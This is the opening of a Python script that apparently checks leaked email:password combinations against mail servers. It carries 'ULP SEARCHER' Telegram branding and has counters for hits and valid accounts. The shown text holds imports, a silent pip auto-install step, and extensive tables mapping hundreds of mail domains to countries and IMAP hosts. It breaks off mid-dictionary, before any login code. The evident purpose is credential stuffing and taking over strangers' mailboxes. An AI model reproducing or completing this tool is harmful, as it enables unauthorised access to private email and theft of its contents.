import os
import sys
import re
import time
import imaplib
import ssl
import socket
import struct
import base64
import threading
import queue
import subprocess
from datetime import datetime, timedelta
from email.header import decode_header
from pathlib import Path
from typing import Optional

socket.setdefaulttimeout(20)

def auto_install():
    for pkg in ["colorama"]:
        try: __import__(pkg)
        except ImportError:
            try: subprocess.check_call([sys.executable, "-m", "pip", "install", pkg],
                                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            except Exception: pass

auto_install()
from colorama import init, Fore, Style
init(autoreset=True)

APP_VERSION = "5.2"
DEV = "@watronsgeteway"

C_MAIN = Fore.MAGENTA
C_DIM = Fore.LIGHTBLACK_EX
C_INFO = Fore.CYAN
C_HIT = Fore.GREEN
C_WARN = Fore.YELLOW
C_ERR = Fore.RED
C_WHITE = Fore.WHITE
C_END = Style.RESET_ALL

lock = threading.Lock()
print_lock = threading.Lock()
checked = 0
hits_count = 0
valid_count = 0
bad_count = 0
fail_count = 0
start_time = 0.0
SESSION_DIR: Optional[Path] = None
BASE_DIR: Optional[Path] = None
SEARCH_KEYWORD = ""
MAX_LINES_PER_FILE = 1000

valid_part_counts = {}
valid_line_counts = {}
country_counts = {}

HEADER_LINES = (
    "ULP SEARCHER - https://t.me/UltimateUlpSearchBot\n"
    "TELEGRAM CHANNELS - https://t.me/+G921URFoR4oyNWI0\n"
) * 10

# ═══════════════════════════════════════════════════════════════
#  ÜLKE TESPİTİ (GENİŞLETİLMİŞ)
# ═══════════════════════════════════════════════════════════════
COUNTRY_NAMES = {
    "US": "USA", "GB": "UNITED KINGDOM", "CA": "CANADA", "AU": "AUSTRALIA",
    "DE": "GERMANY", "FR": "FRANCE", "IT": "ITALY", "ES": "SPAIN", "BR": "BRAZIL",
    "IN": "INDIA", "JP": "JAPAN", "KR": "SOUTH KOREA", "CN": "CHINA", "RU": "RUSSIA",
    "MX": "MEXICO", "SA": "SAUDI ARABIA", "AE": "UAE", "TR": "TURKEY", "NL": "NETHERLANDS",
    "SE": "SWEDEN", "NO": "NORWAY", "DK": "DENMARK", "FI": "FINLAND", "PL": "POLAND",
    "CZ": "CZECHIA", "GR": "GREECE", "PT": "PORTUGAL", "IE": "IRELAND", "CH": "SWITZERLAND",
    "AT": "AUSTRIA", "BE": "BELGIUM", "IS": "ICELAND", "NZ": "NEW ZEALAND", "SG": "SINGAPORE",
    "MY": "MALAYSIA", "ID": "INDONESIA", "TH": "THAILAND", "VN": "VIETNAM", "PH": "PHILIPPINES",
    "PK": "PAKISTAN", "AR": "ARGENTINA", "CL": "CHILE", "CO": "COLOMBIA", "IL": "ISRAEL",
    "IR": "IRAN", "EG": "EGYPT", "NG": "NIGERIA", "KE": "KENYA", "MA": "MOROCCO",
    "PE": "PERU", "BO": "BOLIVIA", "PY": "PARAGUAY", "UY": "URUGUAY", "VE": "VENEZUELA",
    "EC": "ECUADOR", "DO": "DOMINICAN REPUBLIC", "PA": "PANAMA", "GT": "GUATEMALA",
    "CR": "COSTA RICA", "HN": "HONDURAS", "SV": "EL SALVADOR", "NI": "NICARAGUA",
    "CU": "CUBA", "HT": "HAITI", "JM": "JAMAICA", "TT": "TRINIDAD AND TOBAGO",
    "BS": "BAHAMAS", "BB": "BARBADOS", "PR": "PUERTO RICO",
    "TN": "TUNISIA", "DZ": "ALGERIA", "LY": "LIBYA", "SD": "SUDAN", "ET": "ETHIOPIA",
    "TZ": "TANZANIA", "UG": "UGANDA", "RW": "RWANDA", "SN": "SENEGAL", "CI": "IVORY COAST",
    "CM": "CAMEROON", "ZW": "ZIMBABWE", "ZM": "ZAMBIA", "MZ": "MOZAMBIQUE", "AO": "ANGOLA",
    "BW": "BOTSWANA", "NA": "NAMIBIA", "MU": "MAURITIUS", "MG": "MADAGASCAR", "GH": "GHANA",
    "QA": "QATAR", "KW": "KUWAIT", "BH": "BAHRAIN", "OM": "OMAN", "JO": "JORDAN",
    "LB": "LEBANON", "SY": "SYRIA", "IQ": "IRAQ", "PS": "PALESTINE", "YE": "YEMEN",
    "KZ": "KAZAKHSTAN", "UZ": "UZBEKISTAN", "KG": "KYRGYZSTAN", "TJ": "TAJIKISTAN",
    "TM": "TURKMENISTAN", "AZ": "AZERBAIJAN", "AM": "ARMENIA", "GE": "GEORGIA",
    "MD": "MOLDOVA", "BY": "BELARUS", "LT": "LITHUANIA", "LV": "LATVIA", "EE": "ESTONIA",
    "HR": "CROATIA", "SI": "SLOVENIA", "RS": "SERBIA", "BA": "BOSNIA", "MK": "NORTH MACEDONIA",
    "AL": "ALBANIA", "ME": "MONTENEGRO", "CY": "CYPRUS", "MT": "MALTA", "LU": "LUXEMBOURG",
    "LI": "LIECHTENSTEIN", "MC": "MONACO", "AD": "ANDORRA", "SM": "SAN MARINO", "VA": "VATICAN",
    "LK": "SRI LANKA", "NP": "NEPAL", "BT": "BHUTAN", "MV": "MALDIVES", "AF": "AFGHANISTAN",
    "MM": "MYANMAR", "KH": "CAMBODIA", "LA": "LAOS", "BN": "BRUNEI", "PG": "PAPUA NEW GUINEA",
    "FJ": "FIJI", "WS": "SAMOA", "TO": "TONGA", "SB": "SOLOMON ISLANDS", "VU": "VANUATU",
    "UNKNOWN": "UNKNOWN"
}

FLAGS = {
    "US": "🇺🇸", "GB": "🇬🇧", "CA": "🇨🇦", "AU": "🇦🇺", "DE": "🇩🇪",
    "FR": "🇫🇷", "IT": "🇮🇹", "ES": "🇪🇸", "BR": "🇧🇷", "IN": "🇮🇳",
    "JP": "🇯🇵", "KR": "🇰🇷", "CN": "🇨🇳", "RU": "🇷🇺", "MX": "🇲🇽",
    "SA": "🇸🇦", "AE": "🇦🇪", "TR": "🇹🇷", "NL": "🇳🇱", "SE": "🇸🇪",
    "NO": "🇳🇴", "DK": "🇩🇰", "FI": "🇫🇮", "PL": "🇵🇱", "CZ": "🇨🇿",
    "GR": "🇬🇷", "PT": "🇵🇹", "IE": "🇮🇪", "CH": "🇨🇭", "AT": "🇦🇹",
    "BE": "🇧🇪", "IS": "🇮🇸", "NZ": "🇳🇿", "SG": "🇸🇬", "MY": "🇲🇾",
    "ID": "🇮🇩", "TH": "🇹🇭", "VN": "🇻🇳", "PH": "🇵🇭", "PK": "🇵🇰",
    "AR": "🇦🇷", "CL": "🇨🇱", "CO": "🇨🇴", "IL": "🇮🇱", "IR": "🇮🇷",
    "EG": "🇪🇬", "NG": "🇳🇬", "KE": "🇰🇪", "MA": "🇲🇦", "UNKNOWN": "🏴"
}

PROVIDER_COUNTRY = {
    "gmail.com": "US", "googlemail.com": "US", "yahoo.com": "US", "ymail.com": "US",
    "outlook.com": "US", "hotmail.com": "US", "live.com": "US", "msn.com": "US",
    "aol.com": "US", "icloud.com": "US", "me.com": "US", "mac.com": "US",
    "gmx.com": "US", "gmx.net": "DE", "gmx.de": "DE", "web.de": "DE", "t-online.de": "DE",
    "freenet.de": "DE", "1und1.de": "DE", "mail.com": "US", "zoho.com": "US",
    "yandex.com": "RU", "yandex.ru": "RU", "blueyonder.co.uk": "GB", "ntlworld.com": "GB",
    "virginmedia.com": "GB", "btinternet.com": "GB", "sky.com": "GB", "talktalk.net": "GB",
    "orange.fr": "FR", "free.fr": "FR", "laposte.net": "FR", "libero.it": "IT",
    "seznam.cz": "CZ", "wp.pl": "PL", "o2.pl": "PL", "interia.pl": "PL",
    "rambler.ru": "RU", "mail.ru": "RU", "naver.com": "KR", "qq.com": "CN",
    "comcast.net": "US", "verizon.net": "US", "att.net": "US", "cox.net": "US",
    "sbcglobal.net": "US", "bellsouth.net": "US", "charter.net": "US", "shaw.ca": "CA",
    "rogers.com": "CA", "telus.net": "CA", "bigpond.com": "AU", "optusnet.com.au": "AU",
    "xtra.co.nz": "NZ", "posteo.de": "DE", "mailbox.org": "DE", "windstream.net": "US",
    "tinyworld.co.uk": "GB", "tiscali.co.uk": "GB", "lineone.net": "GB",
    "windstream.net": "US", "suddenlink.net": "US", "mediacomcc.com": "US",
    "rr.com": "US", "twc.com": "US", "roadrunner.com": "US", "hawaii.rr.com": "US",
    "sbcglobal.net": "US", "bellsouth.net": "US", "pacbell.net": "US",
    "ameritech.net": "US", "swbell.net": "US", "nvbell.net": "US",
    "rr.com": "US", "brighthouse.com": "US", "frontier.com": "US",
    "frontiernet.net": "US", "centurylink.net": "US", "q.com": "US",
    "wowway.com": "US", "optimum.net": "US", "rcn.com": "US", "juno.com": "US",
    "netzero.net": "US", "netzero.com": "US", "bluelight.com": "US",
    "earthlink.net": "US", "cox.net": "US", "charter.net": "US",
    "comcast.net": "US", "verizon.net": "US", "att.net": "US",
    "uol.com.br": "BR", "bol.com.br": "BR", "terra.com.br": "BR", "ig.com.br": "BR",
    "r7.com": "BR", "zipmail.com.br": "BR", "globomail.com": "BR",
    "prodigy.net.mx": "MX", "telcel.com": "MX", "terra.com.mx": "MX",
    "fibertel.com.ar": "AR", "speedy.com.ar": "AR", "ciudad.com.ar": "AR",
    "arnet.com.ar": "AR", "vtr.net": "CL", "entelmail.cl": "CL",
    "etb.net.co": "CO", "cantv.net": "VE",
    "sfr.fr": "FR", "neuf.fr": "FR", "numericable.fr": "FR", "bbox.fr": "FR",
    "club-internet.fr": "FR", "aliceadsl.fr": "FR", "9online.fr": "FR", "cegetel.net": "FR",
    "tiscali.it": "IT", "virgilio.it": "IT", "tin.it": "IT", "alice.it": "IT",
    "fastwebnet.it": "IT", "telecomitalia.it": "IT", "inwind.it": "IT",
    "terra.es": "ES", "ya.com": "ES", "ono.com": "ES", "movistar.es": "ES",
    "euskaltel.net": "ES", "telefonica.net": "ES", "wanadoo.es": "ES",
    "xs4all.nl": "NL", "ziggo.nl": "NL", "kpnmail.nl": "NL", "hetnet.nl": "NL",
    "planet.nl": "NL", "online.nl": "NL", "home.nl": "NL", "upcmail.nl": "NL",
    "telenor.no": "NO", "telenor.se": "SE", "online.no": "NO", "c2i.net": "NO",
    "bredband.net": "SE", "comhem.se": "SE", "bahnhof.se": "SE", "spray.se": "SE",
    "passagen.se": "SE", "tele2.se": "SE", "tele2.no": "NO", "tele2.com": "SE",
    "elisa.fi": "FI", "saunalahti.fi": "FI", "luukku.com": "FI", "suomi24.fi": "FI",
    "kolumbus.fi": "FI",
    "seznam.cz": "CZ", "centrum.cz": "CZ", "email.cz": "CZ", "volny.cz": "CZ", "atlas.cz": "CZ",
    "azet.sk": "SK", "zoznam.sk": "SK", "post.sk": "SK",
    "wp.pl": "PL", "onet.pl": "PL", "o2.pl": "PL", "interia.pl": "PL",
    "gazeta.pl": "PL", "tlen.pl": "PL", "poczta.onet.pl": "PL",
    "rambler.ru": "RU", "ukr.net": "UA", "i.ua": "UA", "meta.ua": "UA",
    "mail.bg": "BG", "abv.bg": "BG",
    "naver.com": "KR", "hanmail.net": "KR", "daum.net": "KR", "nate.com": "KR",
    "korea.com": "KR", "chollian.net": "KR", "dreamwiz.com": "KR", "kornet.net": "KR",
    "paran.com": "KR",
    "nifty.com": "JP", "biglobe.ne.jp": "JP", "so-net.ne.jp": "JP", "ocn.ne.jp": "JP",
    "plala.or.jp": "JP", "infoseek.jp": "JP", "goo.jp": "JP", "excite.co.jp": "JP",
    "ybb.ne.jp": "JP", "mopera.net": "JP", "docomo.ne.jp": "JP", "ezweb.ne.jp": "JP",
    "softbank.ne.jp": "JP",
    "qq.com": "CN", "foxmail.com": "CN", "163.com": "CN", "126.com": "CN",
    "yeah.net": "CN", "188.com": "CN", "21cn.com": "CN", "sina.com": "CN",
    "sina.cn": "CN", "sohu.com": "CN", "139.com": "CN", "wo.cn": "CN",
    "189.cn": "CN", "aliyun.com": "CN", "tom.com": "CN", "263.net": "CN",
    "china.com": "CN", "netease.com": "CN", "vip.163.com": "CN", "vip.126.com": "CN",
    "vip.sina.com": "CN",
    "rediffmail.com": "IN", "rediff.com": "IN", "sify.com": "IN",
    "indiatimes.com": "IN", "in.com": "IN", "airtelmail.in": "IN",
    "mtnl.net.in": "IN", "vsnl.net": "IN", "vsnl.com": "IN",
    "bsnl.in": "IN", "dataone.in": "IN", "tataindicom.com": "IN",
    "maktoob.com": "AE", "batelco.com.bh": "BH", "sahilonline.net": "JO",
    "sananet.net": "YE", "cytanet.com.cy": "CY", "walla.co.il": "IL",
    "walla.com": "IL", "bezeqint.net": "IL", "netvision.net.il": "IL", "012.net.il": "IL",
    "bigpond.com": "AU", "optusnet.com.au": "AU", "iinet.net.au": "AU",
    "westnet.com.au": "AU", "tpg.com.au": "AU", "internode.on.net": "AU",
    "dodo.com.au": "AU", "iprimus.com.au": "AU", "ozemail.com.au": "AU",
    "xtra.co.nz": "NZ", "vodafone.co.nz": "NZ", "slingshot.co.nz": "NZ", "orcon.net.nz": "NZ",
    "sympatico.ca": "CA", "bell.net": "CA", "bell.ca": "CA",
    "videotron.ca": "CA", "cogeco.ca": "CA", "eastlink.ca": "CA",
    "accesscomm.ca": "CA", "mts.net": "CA", "sasktel.net": "CA",
    "telkomsa.net": "ZA", "mweb.co.za": "ZA", "webmail.co.za": "ZA",
    "vodamail.co.za": "ZA", "mtnloaded.co.za": "ZA",
    "lycos.com": "US", "lycos.co.uk": "GB", "lycos.de": "DE", "lycos.fr": "FR",
    "lycos.it": "IT", "lycos.es": "ES", "lycosmail.com": "US",
    "excite.com": "US", "excite.co.uk": "GB", "excite.it": "IT", "excite.de": "DE", "excite.fr": "FR",
    "inbox.com": "US", "mailinator.com": "US", "yopmail.com": "FR",
    "tweakmail.com": "US", "duck.com": "US", "duckduckgo.com": "US",
    "zoho.com": "US", "zohomail.com": "US", "zoho.in": "IN", "zoho.eu": "EU",
    "zoho.com.au": "AU", "zoho.jp": "JP",
}

TLD_COUNTRY = {
    "uk": "GB", "de": "DE", "fr": "FR", "it": "IT", "es": "ES", "nl": "NL",
    "be": "BE", "ch": "CH", "at": "AT", "se": "SE", "no": "NO", "dk": "DK",
    "fi": "FI", "ie": "IE", "pt": "PT", "pl": "PL", "cz": "CZ", "sk": "SK",
    "hu": "HU", "ro": "RO", "bg": "BG", "gr": "GR", "tr": "TR", "ru": "RU",
    "ua": "UA", "us": "US", "ca": "CA", "au": "AU", "nz": "NZ", "za": "ZA",
    "in": "IN", "pk": "PK", "bd": "BD", "jp": "JP", "kr": "KR", "cn": "CN",
    "tw": "TW", "hk": "HK", "sg": "SG", "my": "MY", "th": "TH", "vn": "VN",
    "ph": "PH", "id": "ID", "br": "BR", "mx": "MX", "ar": "AR", "cl": "CL",
    "co": "CO", "il": "IL", "ir": "IR", "sa": "SA", "ae": "AE", "eg": "EG",
    "ng": "NG", "ke": "KE", "ma": "MA", "pe": "PE", "bo": "BO", "py": "PY",
    "uy": "UY", "ve": "VE", "ec": "EC", "do": "DO", "pa": "PA", "gt": "GT",
    "cr": "CR", "hn": "HN", "sv": "SV", "ni": "NI", "cu": "CU", "ht": "HT",
    "jm": "JM", "tt": "TT", "bs": "BS", "bb": "BB", "pr": "PR",
    "tn": "TN", "dz": "DZ", "ly": "LY", "sd": "SD", "et": "ET", "tz": "TZ",
    "ug": "UG", "rw": "RW", "sn": "SN", "ci": "CI", "cm": "CM", "zw": "ZW",
    "zm": "ZM", "mz": "MZ", "ao": "AO", "bw": "BW", "na": "NA", "mu": "MU",
    "mg": "MG", "gh": "GH", "qa": "QA", "kw": "KW", "bh": "BH", "om": "OM",
    "jo": "JO", "lb": "LB", "sy": "SY", "iq": "IQ", "ps": "PS", "ye": "YE",
    "kz": "KZ", "uz": "UZ", "kg": "KG", "tj": "TJ", "tm": "TM", "az": "AZ",
    "am": "AM", "ge": "GE", "md": "MD", "by": "BY", "lt": "LT", "lv": "LV",
    "ee": "EE", "hr": "HR", "si": "SI", "rs": "RS", "ba": "BA", "mk": "MK",
    "al": "AL", "me": "ME", "cy": "CY", "mt": "MT", "is": "IS", "lu": "LU",
    "li": "LI", "mc": "MC", "ad": "AD", "sm": "SM", "va": "VA",
    "lk": "LK", "np": "NP", "bt": "BT", "mv": "MV", "af": "AF", "mm": "MM",
    "kh": "KH", "la": "LA", "bn": "BN", "pg": "PG", "fj": "FJ", "ws": "WS",
    "to": "TO", "sb": "SB", "vu": "VU",
}

def flag_of(code: str) -> str:
    return FLAGS.get(code.upper(), "🏴")

def country_for(email: str) -> str:
    if "@" not in email:
        return "UNKNOWN"
    domain = email.split("@", 1)[1].lower()
    if domain in PROVIDER_COUNTRY:
        return PROVIDER_COUNTRY[domain]
    tld = domain.rsplit(".", 1)[-1]
    if tld in TLD_COUNTRY:
        return TLD_COUNTRY[tld]
    # Bilinmeyen TLD'ler için ülke kodunu direkt TLD'den türet
    if len(tld) == 2:
        return tld.upper()
    return "UNKNOWN"

def _grp(host: str, *domains: str, port: int = 993, mode: str = "ssl") -> dict:
    return {d: (host, port, mode) for d in domains}

PROVIDERS = {}
PROVIDERS.update(_grp("imap.gmail.com", "gmail.com", "googlemail.com"))
_MS = "outlook.office365.com"
PROVIDERS.update(_grp(_MS,
    "outlook.com", "outlook.co.uk", "outlook.de", "outlook.fr", "outlook.it",
    "outlook.es", "outlook.nl", "outlook.be", "outlook.at", "outlook.ch",
    "outlook.dk", "outlook.se", "outlook.no", "outlook.fi", "outlook.ie",
    "outlook.pt", "outlook.gr", "outlook.pl", "outlook.cz", "outlook.ro",
    "outlook.hu", "outlook.bg", "outlook.co.jp", "outlook.jp", "outlook.kr",
    "outlook.com.au", "outlook.co.nz", "outlook.co.in", "outlook.com.sg",
    "outlook.com.my", "outlook.co.id", "outlook.ph", "outlook.com.vn",
    "outlook.com.hk", "outlook.com.tw", "outlook.com.br", "outlook.com.mx",
    "outlook.com.ar", "outlook.com.tr", "outlook.com.sa", "outlook.ae",
    "hotmail.com", "hotmail.co.uk", "hotmail.de", "hotmail.fr", "hotmail.it",
    "hotmail.es", "hotmail.nl", "hotmail.be", "hotmail.at", "hotmail.ch",
    "hotmail.dk", "hotmail.se", "hotmail.no", "hotmail.fi", "hotmail.ie",
    "hotmail.pt", "hotmail.gr", "hotmail.pl", "hotmail.cz", "hotmail.ro",
    "hotmail.co.jp", "hotmail.com.au", "hotmail.co.nz", "hotmail.co.in",
    "hotmail.com.br", "hotmail.com.mx", "hotmail.com.ar", "hotmail.com.tr",
    "hotmail.com.sa", "hotmail.ae",
    "live.com", "live.co.uk", "live.de", "live.fr", "live.it", "live.es",
    "live.nl", "live.be", "live.at", "live.ch", "live.dk", "live.se",
    "live.no", "live.fi", "live.ie", "live.pt", "live.pl", "live.cz",
    "live.ro", "live.co.jp", "live.jp", "live.kr", "live.com.au",
    "live.co.nz", "live.co.in", "live.com.sg", "live.com.my", "live.co.id",
    "live.ph", "live.com.vn", "live.com.hk", "live.com.tw", "live.com.br",
    "live.com.mx", "live.com.ar", "live.com.tr", "live.com.sa", "msn.com",
))
_YH = "imap.mail.yahoo.com"
PROVIDERS.update(_grp(_YH,
    "yahoo.com", "yahoo.co.uk", "yahoo.de", "yahoo.fr", "yahoo.it",
    "yahoo.es", "yahoo.nl", "yahoo.be", "yahoo.at", "yahoo.ch",
    "yahoo.dk", "yahoo.se", "yahoo.no", "yahoo.fi", "yahoo.ie",
    "yahoo.pt", "yahoo.gr", "yahoo.ro", "yahoo.pl", "yahoo.cz",
    "yahoo.hu", "yahoo.bg", "yahoo.co.jp", "yahoo.co.kr",
    "yahoo.com.au", "yahoo.co.nz", "yahoo.co.in", "yahoo.com.sg",
    "yahoo.com.my", "yahoo.co.id", "yahoo.com.ph", "yahoo.com.vn",
    "yahoo.com.hk", "yahoo.com.tw", "yahoo.com.br", "yahoo.com.mx",
    "yahoo.com.ar", "yahoo.com.co", "yahoo.com.pe", "yahoo.com.tr",
    "yahoo.com.sa", "yahoo.ae", "yahoo.com.ng", "yahoo.co.za",
    "yahoo.co.il", "ymail.com", "rocketmail.com",
))
PROVIDERS.update(_grp("imap.aol.com", "aol.com", "aol.co.uk", "aol.de", "aol.fr", "aol.it", "aol.es", "aol.jp", "aol.ca", "aim.com"))
PROVIDERS.update(_grp("imap.mail.me.com", "icloud.com", "me.com", "mac.com"))
PROVIDERS.update(_grp("imap.yandex.com", "yandex.com", "yandex.ru", "yandex.by", "yandex.kz", "yandex.ua", "ya.ru", "yandex.com.tr"))
PROVIDERS.update(_grp("imap.mail.ru", "mail.ru", "inbox.ru", "bk.ru", "list.ru", "internet.ru"))
PROVIDERS.update(_grp("imap.zoho.com", "zoho.com", "zohomail.com"))
PROVIDERS.update(_grp("imap.zoho.in", "zoho.in"))
PROVIDERS.update(_grp("imap.zoho.eu", "zoho.eu"))
PROVIDERS.update(_grp("imap.zoho.com.au", "zoho.com.au"))
PROVIDERS.update(_grp("imap.zoho.jp", "zoho.jp"))
PROVIDERS.update(_grp("imap.gmx.com", "gmx.com", "gmx.co.uk", "gmx.fr", "gmx.es", "gmx.us"))
PROVIDERS.update(_grp("imap.gmx.net", "gmx.net", "gmx.de", "gmx.at", "gmx.ch"))
PROVIDERS.update({
    "web.de": ("imap.web.de", 993, "ssl"), "freenet.de": ("imap.freenet.de", 993, "ssl"),
    "t-online.de": ("secureimap.t-online.de", 993, "ssl"), "1und1.de": ("imap.1und1.de", 993, "ssl"),
    "online.de": ("imap.1und1.de", 993, "ssl"), "arcor.de": ("imap.arcor.de", 993, "ssl"),
    "posteo.de": ("posteo.de", 993, "ssl"), "posteo.net": ("posteo.de", 993, "ssl"),
    "mailbox.org": ("imap.mailbox.org", 993, "ssl"), "hushmail.com": ("imap.hushmail.com", 993, "ssl"),
    "hush.com": ("imap.hushmail.com", 993, "ssl"), "hushmail.me": ("imap.hushmail.com", 993, "ssl"),
    "runbox.com": ("imap.runbox.com", 993, "ssl"),
})
PROVIDERS.update(_grp("imap.fastmail.com", "fastmail.com", "fastmail.fm", "fastmail.us", "fastmail.co.uk"))
PROVIDERS.update({"tutanota.com": ("imap.tutanota.com", 993, "ssl"), "tuta.io": ("imap.tutanota.com", 993, "ssl"), "tuta.com": ("imap.tutanota.com", 993, "ssl")})
PROVIDERS.update(_grp("imap.mail.com",
    "mail.com", "email.com", "usa.com", "post.com", "europe.com", "dr.com",
    "consultant.com", "engineer.com", "doctor.com", "lawyer.com", "musician.org",
    "programmer.net", "teacher.com", "accountant.com", "scientist.com",
    "executive.com", "techie.com", "linuxmail.org", "iname.com", "mymail.com",
))
PROVIDERS.update(_grp("mail.btinternet.com", "btinternet.com", "btopenworld.com"))
PROVIDERS.update({
    "virginmedia.com": ("imap.virginmedia.com", 993, "ssl"),
    "ntlworld.com": ("imap.ntlworld.com", 993, "ssl"),
    "sky.com": ("imap.tools.sky.com", 993, "ssl"),
    "talktalk.net": ("imap.talktalk.net", 993, "ssl"),
    "plus.net": ("imap.plus.net", 993, "ssl"),
    "waitrose.com": ("imap.waitrose.com", 993, "ssl"),
    "tesco.net": ("imap.tesco.net", 993, "ssl"),
    "freeserve.co.uk": ("imap.freeserve.co.uk", 993, "ssl"),
    "supanet.com": ("imap.supanet.com", 993, "ssl"),
    "ukonline.co.uk": ("imap.ukonline.co.uk", 993, "ssl"),
    "tinyworld.co.uk": ("imap.tiscali.co.uk", 993, "ssl"),
})
PROVIDERS.update(_grp("imap.tiscali.co.uk", "tiscali.co.uk", "lineone.net"))
PROVIDERS.update(_grp("imap.orange.net", "orange.net", "orangehome.co.uk"))
PROVIDERS.update({
    "comcast.net": ("imap.comcast.net", 993, "ssl"), "verizon.net": ("imap.verizon.net", 993, "ssl"),
    "cox.net": ("imap.cox.net", 993, "ssl"), "charter.net": ("mobile.charter.net", 993, "ssl"),
    "earthlink.net": ("imap.earthlink.net", 993, "ssl"), "windstream.net": ("imap.windstream.net", 993, "ssl"),
    "centurylink.net": ("imap.centurylink.net", 993, "ssl"), "q.com": ("imap.q.com", 993, "ssl"),
    "suddenlink.net": ("imap.suddenlink.net", 993, "ssl"), "wowway.com": ("imap.wowway.com", 993, "ssl"),
    "mediacomcc.com": ("imap.mediacomcc.com", 993, "ssl"), "optimum.net": ("imap.optimum.net", 993, "ssl"),
    "rcn.com": ("imap.rcn.com", 993, "ssl"), "juno.com": ("imap.juno.com", 993, "ssl"),
})
PROVIDERS.update(_grp("imap.mail.att.net",
    "att.net", "sbcglobal.net", "pacbell.net", "bellsouth.net", "ameritech.net",
    "prodigy.net", "flash.net", "nvbell.net", "swbell.net", "wans.net",
))
PROVIDERS.update(_grp("imap.rr.com",
    "roadrunner.com", "rr.com", "twc.com", "brighthouse.com", "hawaii.rr.com",
))
PROVIDERS.update(_grp("imap.frontier.com", "frontier.com", "frontiernet.net"))
PROVIDERS.update(_grp("imap.netzero.com", "netzero.net", "netzero.com", "bluelight.com"))
PROVIDERS.update(_grp("imap.wanadoo.fr", "wanadoo.fr"))
PROVIDERS.update(_grp("imap.orange.fr", "orange.fr"))
PROVIDERS.update({
    "free.fr": ("imap.free.fr", 993, "ssl"), "sfr.fr": ("imap.sfr.fr", 993, "ssl"),
    "neuf.fr": ("imap.neuf.fr", 993, "ssl"), "numericable.fr": ("imap.numericable.fr", 993, "ssl"),
    "bbox.fr": ("imap.bbox.fr", 993, "ssl"), "laposte.net": ("imap.laposte.net", 993, "ssl"),
    "club-internet.fr": ("imap.club-internet.fr", 993, "ssl"),
    "aliceadsl.fr": ("imap.aliceadsl.fr", 993, "ssl"),
    "9online.fr": ("imap.9online.fr", 993, "ssl"), "cegetel.net": ("imap.cegetel.net", 993, "ssl"),
})
PROVIDERS.update({
    "tiscali.it": ("imap.tiscali.it", 993, "ssl"), "libero.it": ("imap.libero.it", 993, "ssl"),
    "virgilio.it": ("imap.virgilio.it", 993, "ssl"), "tin.it": ("imap.tin.it", 993, "ssl"),
    "alice.it": ("imap.alice.it", 993, "ssl"), "fastwebnet.it": ("imap.fastwebnet.it", 993, "ssl"),
    "telecomitalia.it": ("imap.telecomitalia.it", 993, "ssl"),
    "inwind.it": ("imap.inwind.it", 993, "ssl"),
})
PROVIDERS.update({
    "wanadoo.es": ("imap.wanadoo.es", 993, "ssl"), "telefonica.net": ("imap.telefonica.net", 993, "ssl"),
    "terra.es": ("imap.terra.es", 993, "ssl"), "ya.com": ("imap.ya.com", 993, "ssl"),
    "ono.com": ("imap.ono.com", 993, "ssl"), "movistar.es": ("imap.movistar.es", 993, "ssl"),
    "euskaltel.net": ("imap.euskaltel.net", 993, "ssl"),
})
PROVIDERS.update({
    "xs4all.nl": ("imap.xs4all.nl", 993, "ssl"), "ziggo.nl": ("imap.ziggo.nl", 993, "ssl"),
    "kpnmail.nl": ("imap.kpnmail.nl", 993, "ssl"), "hetnet.nl": ("imap.hetnet.nl", 993, "ssl"),
    "planet.nl": ("imap.planet.nl", 993, "ssl"), "online.nl": ("imap.online.nl", 993, "ssl"),
    "home.nl": ("imap.home.nl", 993, "ssl"), "upcmail.nl": ("imap.upcmail.nl", 993, "ssl"),
})
PROVIDERS.update(_grp("imap.telia.com", "telia.com"))
PROVIDERS.update(_grp("imap.telia.se", "telia.se"))
PROVIDERS.update(_grp("imap.telia.dk", "telia.dk"))
PROVIDERS.update({
    "telenor.no": ("imap.telenor.no", 993, "ssl"), "telenor.se": ("imap.telenor.se", 993, "ssl"),
    "online.no": ("imap.online.no", 993, "ssl"), "c2i.net": ("imap.c2i.net", 993, "ssl"),
    "bredband.net": ("imap.bredband.net", 993, "ssl"), "comhem.se": ("imap.comhem.se", 993, "ssl"),
    "bahnhof.se": ("imap.bahnhof.se", 993, "ssl"), "spray.se": ("imap.spray.se", 993, "ssl"),
    "passagen.se": ("imap.passagen.se", 993, "ssl"), "tele2.se": ("imap.tele2.se", 993, "ssl"),
    "tele2.no": ("imap.tele2.no", 993, "ssl"), "tele2.com": ("imap.tele2.com", 993, "ssl"),
    "elisa.fi": ("imap.elisa.fi", 993, "ssl"), "saunalahti.fi": ("imap.saunalahti.fi", 993, "ssl"),
    "luukku.com": ("imap.luukku.com", 993, "ssl"), "suomi24.fi": ("imap.suomi24.fi", 993, "ssl"),
    "kolumbus.fi": ("imap.kolumbus.fi", 993, "ssl"),
})
PROVIDERS.update({
    "seznam.cz": ("imap.seznam.cz", 993, "ssl"), "centrum.cz": ("imap.centrum.cz", 993, "ssl"),
    "email.cz": ("imap.email.cz", 993, "ssl"), "volny.cz": ("imap.volny.cz", 993, "ssl"),
    "atlas.cz": ("imap.atlas.cz", 993, "ssl"), "azet.sk": ("imap.azet.sk", 993, "ssl"),
    "zoznam.sk": ("imap.zoznam.sk", 993, "ssl"), "post.sk": ("imap.post.sk", 993, "ssl"),
    "wp.pl": ("imap.wp.pl", 993, "ssl"), "onet.pl": ("imap.onet.pl", 993, "ssl"),
    "o2.pl": ("imap.o2.pl", 993, "ssl"), "interia.pl": ("imap.interia.pl", 993, "ssl"),
    "gazeta.pl": ("imap.gazeta.pl", 993, "ssl"), "tlen.pl": ("imap.tlen.pl", 993, "ssl"),
    "poczta.onet.pl": ("imap.poczta.onet.pl", 993, "ssl"), "rambler.ru": ("imap.rambler.ru", 993, "ssl"),
    "ukr.net": ("imap.ukr.net", 993, "ssl"), "i.ua": ("imap.i.ua", 993, "ssl"),
    "meta.ua": ("imap.meta.ua", 993, "ssl"), "mail.bg": ("imap.mail.bg", 993, "ssl"),
    "abv.bg": ("imap.abv.bg", 993, "ssl"),
})
PROVIDERS.update({
    "naver.com": ("imap.naver.com", 993, "ssl"), "hanmail.net": ("imap.hanmail.net", 993, "ssl"),
    "daum.net": ("imap.daum.net", 993, "ssl"), "nate.com": ("imap.nate.com", 993, "ssl"),
    "korea.com": ("imap.korea.com", 993, "ssl"), "chollian.net": ("imap.chollian.net", 993, "ssl"),
    "dreamwiz.com": ("imap.dreamwiz.com", 993, "ssl"), "kornet.net": ("imap.kornet.net", 993, "ssl"),
    "paran.com": ("imap.paran.com", 993, "ssl"),
})
PROVIDERS.update({
